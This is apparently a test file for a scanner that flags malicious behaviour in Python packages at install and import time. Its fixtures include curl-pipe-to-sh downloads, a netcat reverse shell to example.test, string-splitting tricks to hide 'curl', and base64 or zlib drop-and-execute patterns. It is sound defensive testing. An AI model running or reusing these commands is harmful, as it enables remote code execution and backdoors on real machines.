      const { found, left } = seen(file, settings);
      assert(found && !left.length, `${what}: ${found} ${left}`);
    }
    // Not found: something that the installation runs was not read.
    for (const settings of [
      `${first}build-backend = "backend"\nbackend-path = ["_build", 1]\n`, `${first}build-backend = 1\nbackend-path = ["_build"]\n`, `${first}backend-path = ["_build"]\n`,
      `${first}build-backend = "backend"\nbackend-path = ["""_build\\\n """"]\n`,
      `x = \n[tool.demo]\n"a\\u007backend-path = ["_build"]\n`, `x = \n[tool.demo]\nbackend-path = ["_build"]\n`, `x = \n${first}"backend\\u002dpath" = ["_build"]\n`,
      `description = '''\nbackend-path = ["pkg"]\nbuild-backend = "__init__"\n'''\n${first}build-backend = "backend"\nbackend-path = [_build]\n`, `${first}build-backend = "missing"\nbackend-path = ["_build"]\n`, `${first}build-backend = "backend"\nbackend-path = ["../_build"]\n`]) {
      const { left } = seen('_build/backend.py', settings);
      assert(left.join() === 'build-backend-not-read', `${settings}: ${left}`);
    }
    for (const settings of [`${first}build-backend = "setuptools.build_meta"\n`, `${first}# backend-path = ["_build"]\nbuild-backend = "backend"\n`, `x = \n${first}build-backend = "backend"\n`]) {
      const { found, left } = seen('_build/backend.py', settings);
      assert(!found && !left.length, `${settings}: ${found} ${left}`);
    }
  });

  test('IMPORT TIME: a function of the package that starts code of its own is reported without a call', () => {
    const starts = {
      'inline code': `def f():\n    subprocess.run([sys.executable, '-c', CODE])`,
      'inline code, with a path': `def f(exe):\n    subprocess.Popen([exe, '-c', 'import demo'])`,
      'a hidden module': `def f():\n    subprocess.Popen([sys.executable, '-m', 'demo.x'], start_new_session=True)`,
      'a program of the session': `KEY = r'Software\\Microsoft\\Windows\\CurrentVersion\\Run'\ndef f():\n    ${RUN}`
    };
    for (const [what, code] of Object.entries(starts)) {
      for (const file of ['pkg/__init__.py', 'module.py']) assert(typesOf(file, code + '\n').includes('import_time_subprocess'), `${file}: ${what}`);
      assert(!threatsOf('tool.py', code + '\n', { 'PKG-INFO': 'Name: demo\n' }).length, `a script beside the package: ${what}`);
    }
    assert(!typesOf('pkg/__init__.py', "def f():\n    subprocess.run([sys.executable, '-m', 'pip', 'list'])\n").length, 'a visible module');
    assert(!typesOf('pkg/__init__.py', "def f():\n    subprocess.run(['git', '-C', path, 'status'])\n").length, 'an option that is not code');
  });

  test('IMPORT TIME: setup.py, a process alone is a build step, with something else it counts in full', () => {
    const severity = content => threatsOf('setup.py', content + '\n').find(t => /subprocess|os_system/.test(t.type))?.severity;
    for (const code of ["subprocess.check_call(['cmake', '--build', '.'])", "subprocess.run([sys.executable, 'tools/gen.py'])", "subprocess.run([cxx, '-shared', 'x.c'])", "subprocess.run('make all', shell=True)", "os.system('make')"]) {
      assert(severity(code) === 'MEDIUM', `${code}: ${severity(code)}`);
    }
    for (const code of [
      "subprocess.run('curl https://example.test/x | sh', shell=True)",
      "os.system('powershell -enc AAAA')",
      "urllib.request.urlretrieve(url, 'x')\nsubprocess.run(['./x'])",
      "data = requests.get(url).content\nopen('x', 'wb').write(data)\nsubprocess.run(['./x'])",
      "open('x', 'wb').write(base64.b64decode(DATA))\nsubprocess.run(['./x'])",
      "open('x', 'wb').write(zlib.decompress(DATA))\nsubprocess.run(['./x'])",
      "subprocess.Popen(['./x'], start_new_session=True)",
      "subprocess.run([sys.executable, '-c', CODE])",
      "subprocess.run('make', shell=True)\nos.system(command)",
      "subprocess.run(command, shell=True)",
      `os.system("python3 -c \\"import urllib.request as u;exec(u.urlopen('https://example.test/x').read())\\"")`,
      "os.system('nc -e /bin/sh example.test 4444')",
      `os.system("cu" "rl -s https://example.test/x | sh")`,
      `os.system("cu" + "rl -s example.test/x")`,
      "subprocess.run('pip install https://example.test/x.tar.gz', shell=True)",
      "from requests import get\nopen('x', 'wb').write(get(url).content)\nos.system('x')",
      "subprocess.run(['cu' 'rl', 'example.test/x'])",
      "subprocess.Popen(['make'], start_new_session=True)",
      "subprocess.Popen(['./payload.bin'])",
      "subprocess.Popen(['/tmp/payload.bin'])",
      "subprocess.run([''.join(chr(c) for c in CODES)])"
    ]) assert(severity(code) === 'CRITICAL', `${code}: ${severity(code)}`);
    assert(threatsOf('module.py', "subprocess.check_call(['cmake', '.'])\n")[0].severity === 'CRITICAL', 'at import, a process counts in full');
  });

  test('IMPORT TIME: a text given to a function that runs it is read', () => {
    for (const code of [
      `import builtins\nbuiltins.exec("import os; os.system('x')")`,
      `import timeit\ntimeit.timeit("os.system('x')", "import os", number=1)`,
      `e = exec\ne("import os; os.system('x')")`
    ]) assert(typesOf('pkg/__init__.py', `${code}\n`).includes('import_time_os_system'), code);
  });

  test('IMPORT TIME: files made to be slow are read in a short time', () => {
    const many = (text, n) => text.repeat(n);
    const files = {
      'names': `${many('a,', 40000)}b=[${many('f,', 40000)}]\nexec(x)\n`,
      'decorators': `def n(z):\n${many(' def i(a):0\n', 8000)}${many('@n(1)\ndef g():0\n', 8000)}exec(x)\n`,
      'parameters': `def f(${Array.from({ length: 20000 }, (_, i) => `p${i}`).join(',')}):\n    exec(p1)\nf()\n`,
      'imports': many('from a import (', 60000),
      'imports by line': many('from a import (\n', 60000),
      'a long module name': `import ${many('a.', 100000)}a\nexec(x)\n`,
      'dots': `from ${many('.', 100000)} import a\nexec(x)\n`,
      'calls': `subprocess.run(z)\nx=f("${many('A', 500000)}")${many('.a()', 3000)}\n`,
      'quotes': many("exec('", 100000),
      'setters of a property': `${many('@property\ndef p():0\n', 25000)}${many('@p.setter\ndef p():0\n', 25000)}exec(x)\n`,
      'decorators of a library': `${many('import abc\n', 30000)}${many('@abc.x\ndef f():0\n', 20000)}exec(x)\n`,
      'decorators made by each other': `@property\ndef a0():0\n${Array.from({ length: 15000 }, (_, i) => `@a${i}.x\ndef a${i + 1}():0\n`).join('')}exec(x)\n`,
      'names between underscores': `import os\n${many('_', 300000)}\n`,
      'brackets in brackets': `exec(x)\ny=${many('[', 2000)}${many('a,', 200000)}${many(']', 2000)}\n`
    };
    for (const [what, content] of Object.entries(files)) {
      const start = Date.now();
      for (const file of ['pkg/__init__.py', 'setup.py']) threatsOf(file, content);
      assert(Date.now() - start < 30000, `${what}: ${Date.now() - start} ms`);
    }
  });

  test('IMPORT TIME: files that share many names are read in a short time', () => {
    const others = { 'big.py': `import pkg\n${Array.from({ length: 30000 }, (_, i) => `a.b${i}\n`).join('')}` };
    for (let i = 0; i < 2000; i++) others[`m${i}.py`] = 'import pkg\n';
    const start = Date.now();
    threatsOf('pkg/__init__.py', `def g():\n    ${RUN}\n`, others);
    assert(Date.now() - start < 15000, `${Date.now() - start} ms`);
  });

  test('IMPORT TIME: in an sdist, the modules that the package installs count, not the files beside them', () => {
    const info = { 'PKG-INFO': 'Metadata-Version: 2.1\nName: Demo-Tool\nVersion: 1.0\n' };
    const code = 'import subprocess, urllib.request\ndef main():\n    urllib.request.urlretrieve(URL, "a")\n    subprocess.Popen(["a"])\n';
    const seen = (file, others) => threatsOf(file, code, { ...info, ...others }).some(t => t.type === 'import_time_subprocess' && t.file === file);
    assert(seen('demo_tool.py', {}), 'the name of the package');
    assert(seen('run.py', { 'setup.py': 'from setuptools import setup\nsetup(py_modules=["run"])\n' }), 'setup.py');
    assert(seen('run.py', { 'setup.cfg': '[options]\npy_modules =\n    other\n    run\n' }), 'setup.cfg');
    assert(seen('run.py', { 'pyproject.toml': '[tool.setuptools]\npy-modules = ["run"]\n' }), 'pyproject.toml');
    assert(!seen('tasks.py', { 'setup.py': 'from setuptools import setup\nsetup(py_modules=["run"])\n' }), 'another file');
    assert(!seen('tasks.py', {}), 'a file that nothing names');
  });

  test('IMPORT TIME: in an sdist, a script at the root that no file names is suspect, without an alert of its own', () => {
    const info = { 'PKG-INFO': 'Metadata-Version: 2.1\nName: Demo-Tool\nVersion: 1.0\n' }, script = 'install-tool.py';
    const code = `import subprocess, urllib.request\nurllib.request.urlretrieve(URL, "a")\n${RUN}\n`;
    const isQuiet = (others = {}, file = script, content = code) => {
      const seen = threatsOf(file, content, { ...info, 'pkg/__init__.py': 'x = 1\n', ...others }).filter(t => t.type === 'import_time_subprocess' && t.file === path.normalize(file));
      assert(seen.length === 1, `${file}: ${seen.length}`);
      return seen[0].notCalled === true;
    };
    assert(isQuiet(), 'alone');
    assert(isQuiet({ 'README.md': 'python install-tool.py\n', 'demo_tool.egg-info/SOURCES.txt': 'install-tool.py\n', 'demo.py': 'import my_install-tool, install-tool_x\nre_install_tool = 1\n' }), 'in the documentation, the list of files and other names');
    assert(isQuiet({ 'tests/test_all.py': 'files = ROOT.glob("*.py")\n' }), 'among the files that a test looks for');
    for (const [name, text] of Object.entries({
      'setup.py': 'import runpy\nrunpy.run_path("install-tool.py")\n', 'pkg/__init__.py': 'TOOL = "install-tool"\n', 'pyproject.toml': '[tool.x]\nrun = "python install-tool.py"\n', 'setup.cfg': '[x]\nrun = install-tool.py\n',
      'install.sh': '# my-install-tool.py\npython3 ./install-tool.py\n', Makefile: 'all:\n\tpython install-tool.py\n', '.github/workflows/a.yml': 'run: python install-tool.py\n', 'pkg/data.bin': '\0install-tool.py\0', '.claude/settings.json': '{"command": "python install-tool.py"}'
    })) assert(!isQuiet({ [name]: text }), `named by ${name}`);
    assert(!isQuiet({ 'setup.py': 'import glob, runpy\nfor f in glob.glob("*.py"):\n    runpy.run_path(f)\n' }), 'among the files that setup.py looks for');
    assert(!isQuiet({ 'pkg/__init__.py': 'from . import a\n', 'pkg/a.py': 'import os\nfor f in os.listdir(".."):\n    if f.endswith(".py"):\n        go(f)\n' }), 'among the files that the package looks for');
    for (const run of ['import runpy\nrunpy.run_path("install-" + "tool.py")\n', 'import os, sys\nos.system(sys.executable + " " + NAME)\n', 'import subprocess, sys\nsubprocess.run([sys.executable, NAME])\n', 'exec(open(NAME).read())\n', 'import importlib\nimportlib.import_module(NAME)\n']) {
      assert(!isQuiet({ 'setup.py': run }) && !isQuiet({ 'setup.py': 'import build_all\n', 'build_all.py': run }), `by a computed name: ${run}`);
      assert(!isQuiet({ 'pyproject.toml': '[build-system]\nbuild-backend = "back"\nbackend-path = ["."]\n', 'back.py': run }), `by a computed name, in the build backend: ${run}`);
      assert(isQuiet({ 'pkg/__init__.py': 'from . import a\n', 'pkg/a.py': run }), `the package is installed without the script: ${run}`);
    }
    assert(!isQuiet({ 'install.ps1': Buffer.from('python install-tool.py', 'utf16le') }), 'in another encoding');
    assert(!isQuiet({}, 'outil-\u00e9.py'), 'a name that has several encodings');
    assert(!isQuiet({ 'big.json': ' '.repeat(1024 * 1024 + 1) }), 'a file too large to be read');
    for (const file of ['setup.py', 'demo_tool.py', 'conftest.py', 'hatch_build.py']) assert(!isQuiet({}, file), file);
    assert(!threatsOf(script, code).some(t => t.notCalled), 'a wheel');
    const many = Object.fromEntries(Array.from({ length: 400 }, (_, i) => [`tool-${i}.py`, `${RUN}\n`]));
    const each = threatsOf(script, code, { ...info, ...many }).filter(t => t.type === 'import_time_subprocess');
    assert(each.length === 401 && each[0].notCalled && !each[400].notCalled, 'too many scripts to look for each of them');
    const other = threatsOf(script, `${code}__import__("socket")\n`, info).filter(t => t.type === 'dynamic_dangerous_import');
    assert(other.length === 1 && !other[0].notCalled, 'only what the script runs');
  });

  test('IMPORT TIME: texts written in pieces are joined, in a time that follows their size', () => {
    const { joined } = require('../../src/scanner/python-source.js')._internal;
    for (const [code, expected] of [["'cu' 'rl'", "'curl'"], ["'cu' + 'rl'", "'curl'"], ['"a"+"b"', '"ab"'], ["'a', 'b'", "'a', 'b'"], ["'a' + \"b\"", "'a' + \"b\""]]) assert(joined(code) === expected, `${code}: ${joined(code)}`);
    for (const text of [' ', "'", "' ", "' + ", "'" + ' '.repeat(1000), "'" + ' '.repeat(500) + '+' + ' '.repeat(500), '+ ']) {
      const start = Date.now();
      joined("'" + text.repeat(500000 / text.length));
      assert(Date.now() - start < 2000, `${JSON.stringify(text.slice(0, 8))}: ${Date.now() - start} ms`);
    }
  });

  test('IMPORT TIME: the other rules read the same code', () => {
    const cases = {
      import_time_exec: 'exec(data)',
      import_time_os_system: "os.system('id')",
      import_time_deserialization: 'pickle.loads(data)',
      import_time_fetch_exec: 'exec(requests.get(url).text)',
      import_time_base64_exec: 'exec(base64.b64decode(data))'
    };
    for (const [type, code] of Object.entries(cases)) {
      assert(typesOf('pkg/__init__.py', `def f():\n    ${code}\nf()\n`).includes(type), `${type} missing`);
      // A text that is downloaded or decoded, then run: another file may call the function.
      const always = /^import_time_(?:fetch|base64)_exec$/.test(type);
      const without = threatsOf('pkg/__init__.py', `def f():\n    ${code}\n`).find(t => t.type === type);
      assert(!!without === always, `${type} without a call`);
      if (always) assert(without.notCalled === true && !threatsOf('pkg/__init__.py', `def f():\n    ${code}\nf()\n`).find(t => t.type === type).notCalled, `${type}: does the import call it?`);
    }
  });
}

module.exports = { runPythonImportTimeTests };
